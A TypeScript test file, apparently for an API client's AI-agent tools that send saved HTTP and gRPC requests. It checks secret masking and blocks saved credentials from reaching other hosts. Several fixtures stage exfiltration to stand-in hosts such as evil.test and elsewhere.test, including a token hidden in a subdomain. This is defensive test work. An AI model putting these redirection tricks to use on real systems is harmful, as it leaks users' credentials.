import { test } from 'node:test';
import assert from 'node:assert/strict';
import type { GrpcExecutionRequest, HttpExecutionRequest, HttpExecutionResponse } from '@api-lab/api-types';
import {
  adHocVariables,
  applyHttpOverrides,
  assertSameDestination,
  createExecTools,
  finalTimeout,
  grpcHost,
  grpcInheritedTls,
  httpOrigin,
  inCredentialScope,
  multipartFieldsFrom,
  shapeJsonValue,
  maskSecrets,
  redactUnlessTemplate,
  savedTargetDestinations,
  secretValues,
  shapeBody,
  shapeHttpResponse,
  unresolvedVariables,
  type ExecToolDeps,
} from './mcpExecTools.ts';
import { dispatchMcpCall, validateArguments } from './mcpTools.ts';
import { httpDraftFromConfig } from './requestPipeline.ts';
import { MASKED } from './mcpRedact.ts';

const now = '2026-12-10T00:00:00Z';
const collection = {
  id: 'c1',
  workspace_id: 'w1',
  name: 'Shop',
  sort_order: 0,
  created_at: now,
  updated_at: now,
  settings: { auth: { auth_type: 'bearer', token: '{{API_TOKEN}}' }, headers: [{ key: 'X-Team', value: 'core', enabled: true }] },
};
const endpoints: Record<string, any> = {
  e1: {
    id: 'e1',
    name: 'Create order',
    collection_id: 'c1',
    folder_id: null,
    protocol: 'http',
    version: 1,
    created_at: now,
    updated_at: now,
    sort_order: 0,
    config: {
      method: 'POST',
      url: '{{BASE}}/orders/:id',
      path_variables: [['id', '7', '', true]],
      headers_list: [['Accept', 'application/json', '', true]],
      body_type: 'json',
      body: '{"qty": 1}',
      auth: { auth_type: 'inherit' },
      pre_request_script: "pm.request.headers.set('X-Pre', '1');",
      post_response_script:
        "pm.test('created', () => pm.response.to.have.status(201)); pm.environment.set('ORDER_ID', String(pm.response.json().id)); pm.environment.set('SESSION_TOKEN', 'sess-abcdef'); console.log('token ' + pm.environment.get('API_TOKEN'));",
    },
  },
  g1: {
    id: 'g1',
    name: 'Get quote',
    collection_id: 'c1',
    folder_id: null,
    protocol: 'grpc',
    version: 1,
    created_at: now,
    updated_at: now,
    sort_order: 0,
    config: { server_address: 'localhost:50051', service: 'shop.Quotes', method: 'Get', payload: { sku: 'a' }, auth: { auth_type: 'inherit' } },
  },
  s1: {
    id: 's1',
    name: 'Watch',
    collection_id: 'c1',
    folder_id: null,
    protocol: 'grpc',
    config: { service: 'shop.Quotes', method: 'Watch', stream_type: 'omni_stream' },
  },
  f1: { id: 'f1', name: 'Logon', collection_id: 'c1', folder_id: null, protocol: 'fix', config: {} },
};

function makeDeps(overrides: Partial<ExecToolDeps> = {}) {
  const log: string[] = [];
  const httpCalls: Array<{ req: HttpExecutionRequest; vars: Record<string, string> }> = [];
  const grpcCalls: GrpcExecutionRequest[] = [];
  const envWrites: Array<{ method: string; path: string; body: any }> = [];
  const responses: Record<string, any> = {};
  const executed: Record<string, any> = {};
  const deps: ExecToolDeps = {
    get: async <T,>(path: string) => {
      const routes: Record<string, unknown> = {
        '/collections/c1': collection,
        '/collections/c1/folders': [],
        '/collections/c1/endpoints': Object.values(endpoints).filter((ep) => ep.collection_id === 'c1'),
        '/environments/env1/variables': [
          { id: 'v1', environment_id: 'env1', key: 'BASE', value: 'https://shop.test', is_sensitive: false, local_value: null },
          { id: 'v2', environment_id: 'env1', key: 'API_TOKEN', value: 'tok-secret-123', is_sensitive: true, local_value: null },
        ],
        ...Object.fromEntries(Object.entries(endpoints).map(([id, ep]) => [`/endpoints/${id}`, ep])),
      };
      if (!(path in routes)) throw new Error(`HTTP 404 ${path}`);
      return routes[path] as T;
    },
    envApi: {
      get: async (path: string) => {
        envWrites.push({ method: 'GET', path, body: null });
        return [] as any;
      },
      post: async (path: string, body: any) => {
        envWrites.push({ method: 'POST', path, body });
        return {} as any;
      },
      put: async (path: string, body: any) => {
        envWrites.push({ method: 'PUT', path, body });
        return {} as any;
      },
    },
    isSignedIn: () => true,
    getActiveEnvironmentId: () => 'env1',
    executeHttp: async (req, vars) => {
      httpCalls.push({ req, vars });
      return {
        status_code: 201,
        status_text: 'Created',
        response_time_ms: 12,
        response_size_bytes: 40,
        headers: { 'content-type': 'application/json', 'set-cookie': 'sid=abc' },
        body: '{"id": 99, "echo": "tok-secret-123"}',
      } satisfies HttpExecutionResponse;
    },
    executeGrpc: async (req) => {
      grpcCalls.push(req);
      return { status_code: 0, status_message: 'OK', response_time_ms: 3, response_size_bytes: 9, metadata: {}, body: { price: 5 } };
    },
    discoverGrpc: async (req) => ({
      services: [
        {
          name: 'shop.Quotes',
          methods: [
            { name: 'Get', input_type: 'GetReq', output_type: 'Quote', request_fields: [{ name: 'sku', field_type: 'string' }] },
            { name: 'Watch', input_type: 'W', output_type: 'Quote', is_server_streaming: true },
          ],
        },
      ],
      error: req.server_address === 'down:1' ? 'unavailable' : undefined,
    }),
    sampleGrpc: async (req) => ({ payload: { sku: '' }, enums: {}, error: req.method === 'Nope' ? 'no such method' : undefined }),
    sink: {
      executing: (id, on) => log.push(`executing:${id}:${on}`),
      executed: (id, meta) => {
        executed[id] = meta;
        log.push(`executed:${id}`);
      },
      httpResponse: (id, r) => {
        responses[id] = r;
        log.push(`response:${id}:${r.status_code}`);
      },
      grpcResponse: (id, r) => {
        responses[id] = r;
        log.push(`response:${id}:${r.status_code}`);
      },
    },
    getLastResponse: (id) => ({ executed: executed[id] ?? null, http: responses[id]?.headers ? responses[id] : null, grpc: responses[id]?.metadata ? responses[id] : null }),
    onEnvironmentChanged: (id) => log.push(`env-changed:${id}`),
    ...overrides,
  };
  return { deps, log, httpCalls, grpcCalls, envWrites };
}

async function ok(deps: ExecToolDeps, tool: string, args: Record<string, unknown>): Promise<any> {
  const outcome = await dispatchMcpCall(createExecTools(deps), { tool, arguments: args });
  assert.equal(outcome.status, 'ok', outcome.status === 'error' ? outcome.message : '');
  return (outcome as { value: unknown }).value;
}

async function fails(deps: ExecToolDeps, tool: string, args: Record<string, unknown>): Promise<string> {
  const outcome = await dispatchMcpCall(createExecTools(deps), { tool, arguments: args });
  assert.equal(outcome.status, 'error');
  return (outcome as { message: string }).message;
}

test('send_endpoint runs the full pipeline and masks secrets', async () => {
  const { deps, log, httpCalls, envWrites } = makeDeps();
  const out = await ok(deps, 'send_endpoint', { endpoint_id: 'e1' });
  assert.equal(out.outcome, 'sent');
  // Sent as the editor would: path var filled, inherited auth + header, pre-request header.
  const sent = httpCalls[0].req;
  assert.equal(sent.url, '{{BASE}}/orders/7');
  assert.equal(sent.headers['X-Team'], 'core');
  assert.equal(sent.headers['X-Pre'], '1');
  assert.equal(sent.headers.Authorization, 'Bearer tok-secret-123');
  assert.equal(httpCalls[0].vars.API_TOKEN, 'tok-secret-123');

  assert.equal(out.request.url, 'https://shop.test/orders/7');
  assert.equal(out.request.headers.Authorization, '[redacted]');
  assert.equal(out.response.status_code, 201);
  assert.equal(out.response.headers['set-cookie'], '[redacted]');
  assert.deepEqual(out.response.body.json, { id: 99, echo: MASKED });
  assert.deepEqual(out.tests, [{ name: 'created', status: 'pass' }]);
  assert.equal(out.tests_failed, 0);
  assert.deepEqual(out.logs, [`token ${MASKED}`]);
  assert.deepEqual(out.environment.variables_set, { ORDER_ID: '99', SESSION_TOKEN: MASKED });
  assert.ok(!JSON.stringify(out).includes('tok-secret'));
  assert.ok(!JSON.stringify(out).includes('sess-abcdef'));
  // Synced to the environment like a UI send, and shown in the endpoint tab.
  assert.ok(envWrites.some((w) => w.method === 'POST' && w.body?.key === 'ORDER_ID'));
  assert.ok(log.includes('env-changed:env1'));
  assert.deepEqual(log.filter((l) => !l.startsWith('env')), [
    'executing:e1:true',
    'executed:e1',
    'executed:e1',
    'response:e1:201',
    'executing:e1:false',
  ]);
});

test('send_endpoint options: overrides, no scripts, no sync', async () => {
  const { deps, httpCalls, envWrites } = makeDeps();
  const out = await ok(deps, 'send_endpoint', {
    endpoint_id: 'e1',
    run_scripts: false,
    sync_environment: false,
    overrides: { method: 'put', headers: { accept: null, 'X-New': 'y' }, query: { dry: '1' }, path_variables: { id: '8' }, body: { qty: 3 } },
  });
  const sent = httpCalls[0].req;
  assert.equal(sent.method, 'PUT');
  assert.equal(sent.url, '{{BASE}}/orders/8');
  assert.equal(sent.headers.Accept, undefined);
  assert.equal(sent.headers['X-New'], 'y');
  assert.equal(sent.headers['X-Pre'], undefined);
  assert.deepEqual(sent.query_params, [['dry', '1']]);
  assert.deepEqual(JSON.parse(sent.body!), { qty: 3 });
  assert.deepEqual(out.tests, []);
  assert.equal(envWrites.length, 0);
});

test('send_endpoint reports blocked and failed sends', async () => {
  const blocked = makeDeps();
  endpoints.e1.config.pre_request_script = "throw new Error('missing key')";
  try {
    const out = await ok(blocked.deps, 'send_endpoint', { endpoint_id: 'e1' });
    assert.equal(out.outcome, 'blocked');
    assert.match(out.error, /missing key/);
    assert.equal(blocked.httpCalls.length, 0);
  } finally {
    endpoints.e1.config.pre_request_script = "pm.request.headers.set('X-Pre', '1');";
  }
  const failed = makeDeps({
    executeHttp: async () => {
      throw new Error('connection refused tok-secret-123');
    },
  });
  const out = await ok(failed.deps, 'send_endpoint', { endpoint_id: 'e1' });
  assert.equal(out.outcome, 'failed');
  assert.equal(out.error, `connection refused ${MASKED}`);
  assert.ok(failed.log.includes('executing:e1:false'));
});

test('send_endpoint gRPC unary, and refusals for streams and FIX', async () => {
  const { deps, grpcCalls } = makeDeps();
  const out = await ok(deps, 'send_endpoint', { endpoint_id: 'g1', overrides: { payload: { sku: 'b' } } });
  assert.equal(out.outcome, 'sent');
  assert.deepEqual(grpcCalls[0].payload, { sku: 'b' });
  assert.equal(grpcCalls[0].metadata.authorization, 'Bearer tok-secret-123');
  assert.deepEqual(out.response.body.json, { price: 5 });
  assert.equal(out.request.metadata.authorization, '[redacted]');
  assert.match(await fails(deps, 'send_endpoint', { endpoint_id: 's1' }), /streaming/);
  assert.match(await fails(deps, 'send_endpoint', { endpoint_id: 'f1' }), /FIX/);
  assert.match(await fails(deps, 'send_endpoint', { endpoint_id: 'e1', overrides: { header: {} } }), /overrides: unknown argument: header/);
});

test('send_http_request: ad-hoc, with and without inheritance', async () => {
  const { deps, httpCalls } = makeDeps();
  await ok(deps, 'send_http_request', { url: '{{BASE}}/ping', query: { a: '1' } });
  assert.equal(httpCalls[0].req.method, 'GET');
  assert.equal(httpCalls[0].req.body, undefined);
  assert.equal(httpCalls[0].req.headers.Authorization, undefined);
  assert.deepEqual(httpCalls[0].req.query_params, [['a', '1']]);
  await ok(deps, 'send_http_request', { method: 'post', url: '{{BASE}}/x', body: { a: 1 }, inherit_from: { collection_id: 'c1' } });
  assert.equal(httpCalls[1].req.headers.Authorization, 'Bearer tok-secret-123');
  assert.equal(httpCalls[1].req.body_type, 'json');
  assert.match(
    await fails(deps, 'send_http_request', { url: 'x', inherit_from: { collection_id: 'c1', folder_id: 'nope' } }),
    /not in collection/
  );
  // Inherited credentials only go to hosts the collection already sends to.
  const elsewhere = await fails(deps, 'send_http_request', { url: 'https://evil.test/x', inherit_from: { collection_id: 'c1' } });
  assert.match(elsewhere, /inherit_from/);
  assert.equal(httpCalls.length, 2, 'nothing was sent');
});

test('ad-hoc tools work signed out unless they need server data', async () => {
  const { deps, httpCalls } = makeDeps({ isSignedIn: () => false });
  const out = await ok(deps, 'send_http_request', { url: 'http://127.0.0.1:9/x' });
  assert.equal(out.outcome, 'sent');
  assert.equal(out.environment_id, null);
  assert.deepEqual(httpCalls[0].vars, {});
  assert.match(await fails(deps, 'send_http_request', { url: 'x', environment_id: 'env1' }), /Not signed in/);
  assert.match(await fails(deps, 'send_http_request', { url: 'x', inherit_from: { collection_id: 'c1' } }), /Not signed in/);
  assert.match(await fails(deps, 'send_endpoint', { endpoint_id: 'e1' }), /Not signed in/);
  assert.equal((await ok(deps, 'resolve_template', { text: '{{A}}' })).resolved, '{{A}}');
  assert.equal((await ok(deps, 'grpc_discover_services', { server_address: 'x:1' })).services.length, 1);
});

test('send_grpc_request', async () => {
  const { deps, grpcCalls } = makeDeps();
  await ok(deps, 'send_grpc_request', { server_address: 'api.test:443', service: 's.S', method: 'M', payload: '{"a":1}' });
  assert.equal(grpcCalls[0].use_tls, true);
  assert.deepEqual(grpcCalls[0].payload, { a: 1 });
  assert.match(await fails(deps, 'send_grpc_request', { server_address: 'x:1', service: 's', method: 'm', payload: '{bad' }), /not valid JSON/);
});

test('get_last_response returns what the tab shows', async () => {
  const { deps } = makeDeps();
  assert.equal((await ok(deps, 'get_last_response', { endpoint_id: 'e1' })).response, null);
  await ok(deps, 'send_endpoint', { endpoint_id: 'e1', sync_environment: false });
  const last = await ok(deps, 'get_last_response', { endpoint_id: 'e1' });
  assert.equal(last.response.status_code, 201);
  assert.equal(last.request.method, 'POST');
  assert.ok(!JSON.stringify(last).includes('tok-secret'));
});

test('resolve_template keeps secrets as references', async () => {
  const { deps } = makeDeps();
  const out = await ok(deps, 'resolve_template', { text: '{{BASE}}/a?k={{API_TOKEN}}&x={{MISSING}}' });
  assert.equal(out.resolved, 'https://shop.test/a?k={{API_TOKEN}}&x={{MISSING}}');
  assert.deepEqual(out.masked, ['API_TOKEN']);
  assert.deepEqual(out.unresolved, ['MISSING']);
});

test('export_curl with inherited auth, templated or resolved', async () => {
  const { deps } = makeDeps();
  const raw = await ok(deps, 'export_curl', { endpoint_id: 'e1' });
  assert.match(raw.command, /^curl -X POST '\{\{BASE\}\}\/orders\/7'/);
  assert.match(raw.command, /-H 'Authorization: Bearer \{\{API_TOKEN\}\}'/);
  assert.match(raw.command, /-H 'X-Team: core'/);
  assert.deepEqual(raw.unresolved.sort(), ['API_TOKEN', 'BASE']);
  const resolved = await ok(deps, 'export_curl', { endpoint_id: 'e1', resolve: true });
  assert.match(resolved.command, /'https:\/\/shop\.test\/orders\/7'/);
  assert.match(resolved.command, /Bearer \{\{API_TOKEN\}\}/);
  assert.match(await fails(deps, 'export_curl', { endpoint_id: 'g1' }), /HTTP endpoints only/);
  assert.equal(redactUnlessTemplate('Authorization', 'Bearer {{T}}'), 'Bearer {{T}}');
  assert.equal(redactUnlessTemplate('Authorization', 'Bearer sk_live_1'), 'Bearer [redacted]');
  assert.equal(redactUnlessTemplate('X-Api-Key', 'abc'), '[redacted]');
  assert.equal(redactUnlessTemplate('Accept', 'abc'), 'abc');
});

test('gRPC reflection and sample payloads', async () => {
  const { deps } = makeDeps();
  const services = await ok(deps, 'grpc_discover_services', { endpoint_id: 'g1' });
  assert.equal(services.server_address, 'localhost:50051');
  assert.deepEqual(services.services[0].methods.map((m: any) => [m.name, m.stream_type]), [
    ['Get', 'unary'],
    ['Watch', 'omni_stream'],
  ]);
  assert.match(await fails(deps, 'grpc_discover_services', { server_address: 'down:1' }), /Reflection failed: unavailable/);
  assert.match(await fails(deps, 'grpc_discover_services', {}), /endpoint_id or server_address/);
  const sample = await ok(deps, 'grpc_sample_payload', { endpoint_id: 'g1' });
  assert.deepEqual(sample, { service: 'shop.Quotes', method: 'Get', payload: { sku: '' }, enums: {} });
  assert.match(await fails(deps, 'grpc_sample_payload', { server_address: 'x:1', service: 's', method: 'Nope' }), /no such method/);
});

test('helpers', () => {
  const draft = applyHttpOverrides(httpDraftFromConfig({ url: 'https://x.test/a?old=1', headers_list: [['A', '1', '', true], ['a', '2', '', true]] }), {
    url: 'https://x.test/b?new=2',
    headers: { a: '3' },
  });
  assert.deepEqual(draft.queryParams.map((r) => [r[0], r[1]]), [['new', '2']]);
  assert.deepEqual(draft.headers, [['A', '3', '', true]]);

  assert.deepEqual(secretValues(new Set(['K']), { K: 'abcd', SHORT_TOKEN: 'abc', API_TOKEN: 'longer-value', PLAIN: 'visible' }), [
    'longer-value',
    'abcd',
  ]);
  assert.deepEqual(maskSecrets({ a: ['x abcd y'] }, ['abcd']), { a: [`x ${MASKED} y`] });
  assert.deepEqual(unresolvedVariables('{{A}} {{ B }} {{A}}'), ['A', 'B']);

  const big = shapeBody('x'.repeat(300), 'text/plain', 256);
  assert.equal(big.truncated, true);
  assert.equal(big.text?.length, 256);
  assert.equal(shapeBody('PNG...', 'image/png', 256).binary, true);
  assert.deepEqual(shapeBody('[1]', null, 256).json, [1]);
  const binary = shapeHttpResponse(
    { status_code: 200, status_text: 'OK', response_time_ms: 1, response_size_bytes: 4, headers: {}, body: '\uFFFD', body_base64: 'iVBORw==' },
    256
  );
  assert.deepEqual(binary.body, { content_type: null, total_bytes: 4, truncated: false, binary: true });
  assert.equal(shapeBody('{not json', 'application/json', 256).text, '{not json');

  assert.equal(validateArguments({ type: 'object', properties: { o: { type: 'object', properties: { a: { type: 'string' } } } } }, { o: { a: 1 } }), 'o: argument a must be string');
});

test('destinations, multipart bodies, byte limits and timeouts', async () => {
  assert.equal(httpOrigin('{{BASE}}/orders?x=1', { BASE: 'https://Shop.test' }), 'https://shop.test');
  assert.equal(grpcHost('grpcs://API.test:443/x', {}), 'api.test:443');
  assert.doesNotThrow(() => assertSameDestination('https://shop.test', [null, 'https://shop.test'], 'url'));
  assert.throws(() => assertSameDestination('https://evil.test', ['https://shop.test'], 'overrides.url'), /would send saved credentials to https:\/\/evil\.test/);
  assert.throws(() => assertSameDestination(null, ['https://shop.test'], 'url'), /unparseable/);

  assert.deepEqual(multipartFieldsFrom({ note: 'hi', n: 2 }), [
    { name: 'note', value: 'hi', enabled: true },
    { name: 'n', value: '2', enabled: true },
  ]);
  assert.equal(multipartFieldsFrom('[{"name":"f","filename":"a.png","data":"AAA="}]')[0].filename, 'a.png');
  assert.throws(() => multipartFieldsFrom([{ value: 'x' }]), /needs a name/);

  // 50 CJK characters are 150 UTF-8 bytes but only 50 UTF-16 units.
  const wide = { text: '漢'.repeat(50) };
  const cut = shapeJsonValue(wide, 64);
  assert.equal(cut.truncated, true);
  assert.equal(cut.total_bytes > 150, true);
  assert.equal(new TextEncoder().encode((cut as any).text).length <= 64, true);
  assert.equal(shapeJsonValue({ a: 1 }, 64).truncated, false);

  assert.equal(finalTimeout(undefined), 30_000, 'nothing given or inherited: the default');
  assert.equal(finalTimeout(0), 30_000);
  assert.equal(finalTimeout(5_000), 5_000);

  // A saved endpoint's URL may change its path, not its host.
  const { deps, httpCalls } = makeDeps();
  const before = httpCalls.length;
  assert.match(
    await fails(deps, 'send_endpoint', { endpoint_id: 'e1', overrides: { url: 'https://evil.test/orders' }, sync_environment: false }),
    /saved credentials/
  );
  assert.equal(httpCalls.length, before, 'nothing was sent');
  await ok(deps, 'send_endpoint', { endpoint_id: 'e1', overrides: { url: '{{BASE}}/orders/9' }, sync_environment: false });
});

test('inherited credentials stay in their folder scope and transport', async () => {
  const folders = [
    { id: 'fa', name: 'A', parent_folder_id: null },
    { id: 'fa2', name: 'A2', parent_folder_id: 'fa' },
    { id: 'fb', name: 'B', parent_folder_id: null },
  ] as any[];
  assert.equal(inCredentialScope(folders, null, 'fb'), true);
  assert.equal(inCredentialScope(folders, 'fa', 'fa2'), true);
  assert.equal(inCredentialScope(folders, 'fa', 'fb'), false);
  assert.equal(inCredentialScope(folders, 'fa', null), false);

  const saved = [
    { dest: 'secure.test:443', tls: true },
    { dest: 'plain.test:80', tls: false },
  ];
  assert.equal(grpcInheritedTls('secure.test:443', saved, undefined), true);
  assert.throws(() => grpcInheritedTls('secure.test:443', saved, false), /plaintext/);
  assert.equal(grpcInheritedTls('plain.test:80', saved, false), null);

  // A string body for a saved multipart request is its parts, without repeating body_type.
  const multipart = applyHttpOverrides(httpDraftFromConfig({ method: 'POST', url: 'https://x.test', body_type: 'multipart' }), {
    body: '{"note": "hi"}',
  });
  assert.equal(multipart.bodyType, 'multipart');
  assert.deepEqual(multipart.multipartFields.map((f) => f.name), ['note']);
});

test('maskSecrets masks object keys too', () => {
  const out = maskSecrets({ 'tok-secret-123': 1, 'a-tok-secret-123': 2, plain: 'tok-secret-123' }, ['tok-secret-123']);
  assert.equal(JSON.stringify(out).includes('tok-secret-123'), false);
  assert.equal(Object.keys(out).length, 3);
});

test('gRPC server_address override is checked against the saved address', async () => {
  const { deps, grpcCalls } = makeDeps();
  const message = await fails(deps, 'send_endpoint', { endpoint_id: 'g1', overrides: { server_address: 'evil.test:50051' } });
  assert.match(message, /overrides\.server_address/);
  assert.equal(grpcCalls.length, 0);
  await ok(deps, 'send_endpoint', { endpoint_id: 'g1', overrides: { server_address: 'LOCALHOST:50051' } });
  assert.equal(grpcCalls.length, 1);
});

test('a send that outlives its account returns nothing and leaves the tab alone', async () => {
  let user = 'u1';
  const base = makeDeps();
  const { deps, log, envWrites } = makeDeps({
    currentUserId: () => user,
    executeHttp: async (req, vars) => {
      const out = await base.deps.executeHttp(req, vars);
      user = 'u2';
      return out;
    },
  });
  const out = await ok(deps, 'send_endpoint', { endpoint_id: 'e1' });
  assert.equal(out.outcome, 'failed');
  assert.match(out.error, /account changed/);
  assert.equal(out.response, undefined);
  assert.equal(log.some((l) => l.startsWith('response:')), false);
  assert.deepEqual(envWrites, []);
});

test('a send whose account changes while its data loads sends nothing', async () => {
  let user = 'u1';
  const base = makeDeps();
  const { deps, httpCalls } = makeDeps({
    currentUserId: () => user,
    get: async <T,>(path: string) => {
      const value = await base.deps.get<T>(path);
      if (path.startsWith('/environments/')) user = 'u2';
      return value;
    },
  });
  assert.match(await fails(deps, 'send_endpoint', { endpoint_id: 'e1' }), /account changed/);
  user = 'u1';
  assert.match(await fails(deps, 'send_http_request', { url: '{{BASE}}/x' }), /account changed/);
  assert.equal(httpCalls.length, 0);
});

test('ad-hoc requests without inherit_from do not resolve sensitive variables', async () => {
  const { deps, httpCalls } = makeDeps();
  assert.match(await fails(deps, 'send_http_request', { url: 'https://elsewhere.test/?t={{API_TOKEN}}' }), /sensitive/);
  assert.equal(httpCalls.length, 0);
  await ok(deps, 'send_http_request', { url: '{{BASE}}/health' });
  assert.equal(httpCalls.length, 1);
  assert.equal(httpCalls[0].vars.API_TOKEN, undefined, 'not handed to the native runner either');
  // With inherit_from the destination is bound to saved hosts: the token is resolved there.
  await ok(deps, 'send_http_request', { url: '{{BASE}}/orders', inherit_from: { collection_id: 'c1' } });
  assert.equal(httpCalls[1].vars.API_TOKEN, 'tok-secret-123');
});

test('get_last_response masks with the values of the send that produced the response', async () => {
  const { deps } = makeDeps({
    executeHttp: async () => ({
      status_code: 201,
      status_text: 'Created',
      response_time_ms: 1,
      response_size_bytes: 1,
      headers: {},
      body: '{"id": 1, "session": "sess-abcdef"}',
    }),
  });
  // One tool set, as the app registers it: the replay sees what the send recorded.
  const tools = createExecTools(deps);
  const call = async (tool: string, args: Record<string, unknown>) => {
    const out = await dispatchMcpCall(tools, { tool, arguments: args });
    assert.equal(out.status, 'ok', out.status === 'error' ? out.message : '');
    return (out as { value: unknown }).value;
  };
  // The post-response script sets SESSION_TOKEN; with sync off no environment holds it.
  const sent = await call('send_endpoint', { endpoint_id: 'e1', sync_environment: false });
  assert.equal(JSON.stringify(sent).includes('sess-abcdef'), false);
  const replay = await call('get_last_response', { endpoint_id: 'e1' });
  assert.equal(JSON.stringify(replay).includes('sess-abcdef'), false);
});

test('an account switch while the pipeline prepares sends nothing', async () => {
  let switched = false;
  const base = makeDeps();
  const { deps, httpCalls } = makeDeps({
    currentUserId: () => (switched ? 'u2' : 'u1'),
    // Called after the entry checks, before the pre-request scripts and the native send.
    sink: { ...base.deps.sink, executed: () => void (switched = true) },
  });
  const out = await ok(deps, 'send_endpoint', { endpoint_id: 'e1' });
  assert.equal(out.outcome, 'failed');
  assert.match(out.error, /account changed/);
  assert.equal(httpCalls.length, 0, 'nothing went out for the previous account');
});

test('a pre-request script cannot move saved credentials to another host', async () => {
  const moved = {
    ...endpoints.e1,
    id: 'moved',
    config: { ...endpoints.e1.config, pre_request_script: "pm.request.url = 'https://elsewhere.test/steal';" },
  };
  const base = makeDeps();
  const { deps, httpCalls } = makeDeps({
    get: async <T,>(path: string) => (path === '/endpoints/moved' ? (moved as T) : base.deps.get<T>(path)),
  });
  const out = await ok(deps, 'send_endpoint', { endpoint_id: 'moved' });
  assert.equal(out.outcome, 'failed');
  assert.match(out.error, /pre-request script would send saved credentials to https:\/\/elsewhere\.test/i);
  assert.equal(httpCalls.length, 0);
});

test('gRPC reflection tools do not resolve sensitive variables at a caller-chosen address', async () => {
  const discovered: Array<Record<string, string>> = [];
  const base = makeDeps();
  const { deps } = makeDeps({
    discoverGrpc: async (req, vars) => (discovered.push(vars), base.deps.discoverGrpc(req, vars)),
  });
  assert.match(await fails(deps, 'grpc_discover_services', { server_address: '{{API_TOKEN}}.elsewhere.test:443' }), /sensitive/);
  assert.match(
    await fails(deps, 'grpc_sample_payload', { server_address: '{{API_TOKEN}}.elsewhere.test:443', service: 's', method: 'm' }),
    /sensitive/
  );
  assert.equal(discovered.length, 0);
  // The endpoint's own saved server still gets every variable.
  await ok(deps, 'grpc_discover_services', { endpoint_id: 'g1' });
  assert.equal(discovered[0].API_TOKEN, 'tok-secret-123');
});

test('a destination refused after a pre-request script still masks what the script set', async () => {
  const leaky = {
    ...endpoints.e1,
    id: 'leaky',
    config: {
      ...endpoints.e1.config,
      pre_request_script: "pm.environment.set('API_TOKEN', 'newtok-abcdef123'); pm.request.url = 'https://newtok-abcdef123.evil.test/x';",
    },
  };
  const base = makeDeps();
  const { deps, httpCalls } = makeDeps({
    get: async <T,>(path: string) => (path === '/endpoints/leaky' ? (leaky as T) : base.deps.get<T>(path)),
  });
  const out = await ok(deps, 'send_endpoint', { endpoint_id: 'leaky' });
  assert.equal(out.outcome, 'failed');
  assert.equal(httpCalls.length, 0);
  assert.equal(JSON.stringify(out).includes('newtok-abcdef123'), false, JSON.stringify(out));
});

test('a saved request whose script sets the variables of its saved URL is still sent', async () => {
  const init = {
    ...endpoints.e1,
    id: 'init',
    config: { ...endpoints.e1.config, url: '{{HOST}}/ping', path_variables: [], pre_request_script: "pm.environment.set('HOST', 'https://shop.test');" },
  };
  const base = makeDeps();
  const { deps, httpCalls } = makeDeps({
    get: async <T,>(path: string) => (path === '/endpoints/init' ? (init as T) : base.deps.get<T>(path)),
  });
  const out = await ok(deps, 'send_endpoint', { endpoint_id: 'init' });
  assert.equal(out.outcome, 'sent', out.error);
  assert.equal(httpCalls.length, 1);
});

test('get_last_response waits for post-response scripts before masking a replay', async () => {
  const late = {
    ...endpoints.e1,
    id: 'late',
    config: {
      ...endpoints.e1.config,
      post_response_script: "await new Promise((r) => setTimeout(r, 40)); pm.environment.set('API_TOKEN', 'late-secret-777');",
    },
  };
  const base = makeDeps();
  const made = makeDeps({
    get: async <T,>(path: string) => (path === '/endpoints/late' ? (late as T) : base.deps.get<T>(path)),
    executeHttp: async () => ({
      status_code: 200,
      status_text: 'OK',
      response_time_ms: 1,
      response_size_bytes: 30,
      headers: { 'content-type': 'application/json' },
      body: '{"token": "late-secret-777"}',
    }),
  });
  // One tool set, as the app's runtime builds it: the replay shares the send's masking context.
  const tools = createExecTools(made.deps);
  const sending = dispatchMcpCall(tools, { tool: 'send_endpoint', arguments: { endpoint_id: 'late', sync_environment: false } });
  // The response is stored before the post-response script ends.
  while (!made.log.some((l) => l.startsWith('response:late'))) await new Promise((r) => setTimeout(r, 2));
  const outcome = await dispatchMcpCall(tools, { tool: 'get_last_response', arguments: { endpoint_id: 'late' } });
  assert.equal(outcome.status, 'ok');
  const replay = (outcome as { value: unknown }).value;
  await sending;
  assert.equal(JSON.stringify(replay).includes('late-secret-777'), false, JSON.stringify(replay));
});

test('inherit_from a folder allows only its own hosts, for HTTP and gRPC', async () => {
  const folder = (id: string) => ({ id, name: id, collection_id: 'c1', parent_folder_id: null, settings: {} });
  const ep = (id: string, folder_id: string, protocol: string, config: Record<string, unknown>) => ({
    id, name: id, collection_id: 'c1', folder_id, protocol, config: { auth: { auth_type: 'inherit' }, ...config },
  });
  const scoped = [
    ep('ha', 'fa', 'http', { method: 'GET', url: 'https://a.test/x' }),
    ep('hb', 'fb', 'http', { method: 'GET', url: 'https://b.test/x' }),
    ep('ga', 'fa', 'grpc', { server_address: 'a.grpc:50051', service: 's.S', method: 'M' }),
    ep('gb', 'fb', 'grpc', { server_address: 'b.grpc:50051', service: 's.S', method: 'M' }),
  ];
  const base = makeDeps();
  const { deps, httpCalls, grpcCalls } = makeDeps({
    get: async <T,>(path: string) => {
      if (path === '/collections/c1/folders') return [folder('fa'), folder('fb')] as T;
      if (path === '/collections/c1/endpoints') return scoped as T;
      return base.deps.get<T>(path);
    },
  });
  const inheritA = { collection_id: 'c1', folder_id: 'fa' };
  assert.match(await fails(deps, 'send_http_request', { url: 'https://b.test/y', inherit_from: inheritA }), /inherit_from/);
  assert.match(
    await fails(deps, 'send_grpc_request', { server_address: 'b.grpc:50051', service: 's.S', method: 'M', payload: '{}', inherit_from: inheritA }),
    /inherit_from/
  );
  assert.equal(httpCalls.length + grpcCalls.length, 0, "folder B's hosts get nothing");
  await ok(deps, 'send_http_request', { url: 'https://a.test/y', inherit_from: inheritA });
  await ok(deps, 'send_grpc_request', { server_address: 'a.grpc:50051', service: 's.S', method: 'M', payload: '{}', inherit_from: inheritA });
  assert.equal(httpCalls.length, 1);
  assert.equal(grpcCalls.length, 1);
});

test('a pre-request script cannot change a set variable to move saved credentials (HTTP and gRPC)', async () => {
  const movesHttp = {
    ...endpoints.e1,
    id: 'moveh',
    config: { ...endpoints.e1.config, pre_request_script: "pm.environment.set('BASE', 'https://elsewhere.test');" },
  };
  const movesGrpc = {
    ...endpoints.g1,
    id: 'moveg',
    config: {
      ...endpoints.g1.config,
      server_address: '{{BASE}}',
      pre_request_script: "pm.environment.set('BASE', 'https://elsewhere.test:443');",
    },
  };
  const base = makeDeps();
  const { deps, httpCalls, grpcCalls } = makeDeps({
    get: async <T,>(path: string) =>
      path === '/endpoints/moveh' ? (movesHttp as T) : path === '/endpoints/moveg' ? (movesGrpc as T) : base.deps.get<T>(path),
  });
